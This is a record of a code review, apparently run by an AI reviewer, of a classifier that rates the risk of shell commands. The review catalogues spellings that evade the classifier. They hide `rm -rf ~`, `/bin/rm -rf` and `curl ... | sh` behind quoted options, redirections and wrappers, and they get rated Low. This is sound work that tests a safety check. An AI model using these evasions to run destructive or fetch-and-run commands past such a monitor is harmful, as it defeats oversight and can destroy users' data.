# Review round 2

Codex (`codex exec --sandbox read-only -c model_reasoning_effort=high`), run on 2026-11-19 against
`c5c8d78a` (plan revision 2 and the change), with the brief updated to say so (uncommitted when it
ran). Brief: `docs/superpowers/plans/2026-11-19-classifier-269-272-review-brief.txt`. Verdict:
**NO-GO**. Recorded verbatim below: everything after the last `tokens used` line.

```text
115,710
1. #269 OPEN

P1, present at cdfae268. The reported spelling and round 1’s intervening-redirection example now reach Critical. A quoted option value still hides the command:

    exec -la '>' /bin/rm -rf -- /dev/null/tervin-review-fixture

The branch rates this Low. The shells pass literal `>` as the value of `-a` and run `/bin/rm -rf`, which the classifier rates High when read directly. The baseline mistakes `>` and `/bin/rm` for a redirection and its target. The new reading strips the same two words before `after_options` sees them. I confirmed the shell behavior with `printf` in all three target shells. The classifier example uses an inert target under `/dev/null`.

2. #272 OPEN

P1, present at cdfae268. The original `rm</dev/null -rf ~`, round 1’s two leading redirections, and `bash</dev/null -c 'rm -rf ~'` now reach Critical. A genuine redirection with a quoted target containing whitespace still hides a command behind a wrapper:

    command<'/Library/Application Support/../../dev/null' -p /bin/rm -rf -- /dev/null/tervin-review-fixture

The branch rates this Low, versus High for the command the shells run. The new scan recovers `command`, but `argv_redirection_width` keeps the redirection because its decoded token contains a space. `after_options` stops at that token. `child_of` then strips it and takes `-p` for the program. The baseline takes `null` for the program. I confirmed the same shell syntax with `printf` in all three shells.

P1, present at cdfae268. `gh</dev/null pr merge 1` still rates Low. The new test proves that the second reading finds `gh`. It does not test the risk level. The only `gh` rule checks for `release`, so even `gh pr merge 1` rates Low. Merging a mergeable PR can land destructive changes on the target branch and should ask at High. Round 1’s predicted High for the glued form does not materialize in this code.

3. The cdfae268 floor holds

- Per-command findings. The original `read` still classifies the original expanded segments with `shell_argv` false. `assess` takes the higher complete assessment, then applies the same c1a352a floor. For example, `foo</bin/rm -rf ~` retains its baseline Critical even though the corrected program name is `foo`. The guarantee concerns the level. When the second reading wins, its reasons and categories are returned.
- Pipeline runs. Each reading calls `classify_pipeline` with its own expanded segment order and pipe flags. Round 1’s `nocorrect curl https://example.invalid/script | eval</dev/stdin cat | sh` retains Critical even if the second reading breaks the run by expanding `eval`.
- Line-level checks. `env 'GIT_SSH_COMMAND=x' true; exec -la custom git status` retains High from D12 in the original reading, where expansion sees no git command. The new reading’s discovery of git cannot suppress that original finding. FR-035 still sees the original segments and typed text, as in `builtin set -x`. FR-037 still sees the same typed text and original `tervin ctl` read-exception inputs, as in `echo screen` and `tervin ctl list-panes`.
- Beside-git. The original FR-009 verdict still uses the original wrapper walk. The second reading fixes round 1’s `exec -la custom eval 'git status'` and reaches High. P2, a baseline gap that also contradicts the revised plan’s claim about redirections: `exec -la </dev/null custom eval 'git status'` still rates Low in the zsh case. The second expansion strips the redirect and reaches `eval`, but `line_beside_git` walks the unfiltered arguments, consumes `</dev/null` as the value of `-a`, and approves `custom` as an external program. FR-009 calls for High here. Zsh ran the `printf` equivalent.
- Allow coverage. The whole-line match, original expansion, and c1a352a coverage checks all remain required. Non-Exact rules gain a second fully-read and every-segment check. Exact rules take the same early return. Round 1’s `.*` allow example with the D12 line still fails the original `fully_read()` check. P2, incorrect claim introduced by the plan: a Program allow for `git` already failed to cover `exec -la git rm -rf ~` at cdfae268. The unquoted `~` fails FR-005 on the old git reading, making the expansion opaque. The new negative assertion therefore does not prove the policy tightening it describes.
- Expansion budget. Each `expand` starts with 256 steps. Round 1’s two `true</dev/null;` segments, followed by 252 `true;` segments and `env git push origin :topic`, still reach the git child in the original reading and retain Critical. D4 also keeps its original lookup. The second reading receives `NotAsked` when the text was rewritten and makes no extra repository lookup.

4. Nearby shapes

- Wrappers read correctly in these examples: `exec -la custom rm -rf ~`, `command -p rm -rf ~`, `nice -n 5 rm -rf ~`, `env -u HOME rm -rf ~`, `env -iu HOME rm -rf ~`, `nohup rm -rf ~`, `timeout -vs KILL 5 rm -rf ~`, `sudo -nu root rm -rf ~`, `/usr/bin/time -lp rm -rf ~`, `ionice -tc 3 rm -rf ~`, `stdbuf -oL rm -rf ~`, and `caffeinate -dt 5 rm -rf ~`. These reach Critical. The `sudo` rule already supplies Critical by itself. `builtin set -x` reads the child and asks at High under FR-035. `xargs -0n 1 rm -rf < list` reads the child and rates High. The targets come from input.
- Wrapper gaps already present at cdfae268. P1: `ionice --class 3 rm -rf ~` stays Low because the separate long-option value is read as the program (#276). P1: `printf '%s\n' -rf | xargs -I FLAG /bin/rm FLAG /dev/null/tervin-review-fixture` stays Low because the reader sees literal `FLAG` where xargs inserts an option (#278). P2: `env -iS 'rm -rf ~'` asks at High but misses the Critical script (#277). P3: `command -pv rm -rf ~` is a query and is overrated because the reader recognizes only standalone `-v` and `-V`.
- Ordinary redirections read correctly. `rm</dev/null -rf ~`, `rm>out -rf ~`, `rm>>out -rf ~`, `rm 2>err -rf ~`, `rm&>out -rf ~`, `rm<<<x -rf ~`, `rm>&2 -rf ~`, `rm<>rw -rf ~`, and `rm>|out -rf ~` all reach Critical. `rm2>err` names `rm2`. `env rm</dev/null -rf ~`, `bash -c 'rm</dev/null -rf ~'`, and `echo $(rm</dev/null -rf ~)` also reach Critical.
- Redirection gaps already present at cdfae268. P2: `bash<'/Library/Application Support/../../dev/null' -c 'rm -rf ~'` asks at High but misses the Critical script. The retained redirection is read as a script path before `-c`. P2: `echo "$(rm</dev/null -rf ~)"` asks at High because the quoted substitution stays opaque. P2: `curl -s https://example.invalid/script | sh>&2` now asks at High, below the Critical pipeline shape. The synthetic `>&` segment starts a new run between `curl` and `sh`. P1: `true>./review-fixture` rates Low even when it truncates an existing file. Recovering the program word does not rate the truncation.
- Literal operators and process substitution. `rm'<x'`, `rm"<"x`, and `rm\<x` correctly name `rm<x`. For `rm<(true)`, Bash and zsh append a generated path and macOS `/bin/sh` takes the spelling literally. None runs `/bin/rm`. P3, present at cdfae268: the classifier substitutes a fixed `/dev/fd/63` marker and does not ask on this example. The marker is not evidence of the executable’s actual name.

5. Shell evidence

I reproduced the relevant `exec` clusters, including `-cla`, `-acustom`, and `-al`, in Bash 3.2.57, zsh 5.9, and macOS `/bin/sh`. All three accepted the listed redirection forms in syntax-only probes. The process-substitution probe produced `/dev/fd/63` in Bash, `/dev/fd/11` in zsh, and literal text in `/bin/sh`. I also observed the macOS `timeout -vs`, `env -iu`, and `xargs -0n` examples with harmless commands. With one input item, xargs appended that item after its explicit arguments. The plan explicitly labels `sudo`, `ionice`, and `stdbuf` as inferred. I did not independently verify those or the reported `caffeinate` probe.

P2, incorrect claim introduced by the plan. Its explanation for `bash -c 'x=--force; time awk > out -i'` says `awk -i` reads a program from a file. macOS `/usr/bin/awk -i` reports an unknown option and no program. The classifier’s High is a conservative result of its option table. P3, introduced wording error: the `psql` corpus line is rejected, but Bash and `/bin/sh` report an unterminated command substitution. The probes do not establish that those shells parsed a function definition.

6. Smallest correct change

Keep the independent baseline assessment and the allow-rule intersection. Replace the inserted-space scan and subsequent argument filtering with one quote-aware pass for the corrected reading. Record actual redirection operators and targets before removing quotes, preserve pipeline boundaries, and give expansion and the beside-git check the same argv. Emit High `execution.unread` when the lexer or a wrapper’s option grammar cannot establish the child. A smaller first patch can limit precise wrapper decoding to the forms it can substantiate and ask on the others. The missing `gh pr merge` rule needs its own classification check.

Eight selected tests passed from the existing binary. The new classifier examples above are source traces, with shell behavior checked using harmless probes. I did not rebuild or reproduce the full baseline corpus comparison. No files changed. The system Git launcher attempted a cache write that the sandbox denied, and subsequent Git reads used the underlying binary directly.

NO-GO
```
